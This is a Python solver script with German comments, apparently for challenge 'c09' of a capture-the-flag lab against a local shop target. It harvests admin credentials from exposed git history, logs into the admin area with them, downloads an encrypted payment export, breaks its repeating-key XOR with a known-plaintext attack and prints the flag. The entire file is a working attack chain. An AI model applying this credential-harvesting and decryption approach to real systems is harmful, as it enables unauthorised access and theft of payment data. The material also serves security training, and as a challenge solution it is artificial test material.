#!/usr/bin/env python3
"""c09: Verschlüsselter DB-Export aus dem Admin-Bereich. Repeating-Key-XOR mit
Known-Plaintext knacken: Der Klartext ist JSON und beginnt bekannt mit
{"hinweis": "Interner Zahlungsexport". Daraus Schlüssel ableiten, entschlüsseln."""
import base64, re, sys, requests
from _gitwalk import dump_history
BASE = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8080"

# Admin-Credentials aus dem Git-Verlauf (wie c04/c07)
creds = {}
for _, files in dump_history(BASE):
    for name, content in files:
        if name == "config.py":
            for k in ("ADMIN_USER", "ADMIN_PASSWORD"):
                m = re.search(rf"{k} = '([^']+)'", content)
                if m:
                    creds[k] = m.group(1)

s = requests.Session()
s.headers["Host"] = "admin.kernelstore.de"
s.post(f"{BASE}/login", data={"username": creds["ADMIN_USER"], "password": creds["ADMIN_PASSWORD"]})
ct = base64.b64decode(s.get(f"{BASE}/export").content)

# Known-Plaintext -> Schlüsselstrom -> kürzeste Periode = Schlüssel
known = b'{"hinweis": "Interner Zahlungsexport"'
ks = bytes(c ^ p for c, p in zip(ct, known))
for klen in range(1, len(ks) + 1):
    if all(ks[i] == ks[i % klen] for i in range(len(ks))):
        key = ks[:klen]
        break
pt = bytes(ct[i] ^ key[i % len(key)] for i in range(len(ct)))
print(re.search(rb"KS\{[0-9a-f-]{36}\}", pt).group().decode())
